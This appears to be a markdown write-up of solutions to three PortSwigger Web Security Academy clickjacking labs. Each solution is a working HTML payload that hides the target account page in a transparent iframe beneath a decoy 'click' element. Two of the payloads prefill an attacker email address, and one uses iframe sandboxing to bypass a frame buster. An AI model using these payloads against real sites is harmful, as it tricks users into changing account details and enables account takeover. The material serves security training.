<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/clickjacking/lab-basic-csrf-protected):<br>Basic clickjacking with CSRF token protection

</summary>

- Solution

    1. Payload
        ```html
        <style>
            iframe {
                position:relative;
                width:1000px;
                height:700px;
                opacity:0.0001;
                z-index: 2;
            }
            div {
                position:absolute;
                top:515px;
                left:60px;
                z-index: 1;
            }
        </style>
        <div>click</div>
        <iframe src="https://uuid.web-security-academy.net/my-account"></iframe>
        ```

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/clickjacking/lab-prefilled-form-input):<br>Clickjacking with form input data prefilled from a URL parameter

</summary>

- Solution

    1. Payload
        ```html
        <style>
            iframe {
                position:relative;
                width:700px;
                height:500px;
                opacity:0.0001;
                z-index: 2;
            }
            div {
                position:absolute;
                top:450px;
                left:80px;
                z-index: 1;
            }
        </style>
        <div>click</div>
        <iframe src="https://0ad9003504def6cd828decd300f4001f.web-security-academy.net/my-account?email=hameowcker@attacker-website.com"></iframe>
        ```

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/clickjacking/lab-frame-buster-script):<br>Clickjacking with a frame buster script

</summary>

- Solution

    1. Payload.
        ```html
        <style>
        iframe {
            position:relative;
            width:700px;
            height:500px;
            opacity:0.0001;
            z-index: 2;
        }
        div {
            position:absolute;
            top:450px;
            left:80px;
            z-index: 1;
        }
        </style>
        <div>click</div>
        <iframe sandbox="allow-forms"
        src="https://0a6e002403dce8a5806358e6004f00a1.web-security-academy.net/my-account?email=hacker@attacker-website.com"></iframe>
        ```

</details>

> [!NOTE]
> Always use Chromium for Clickjacking labs!
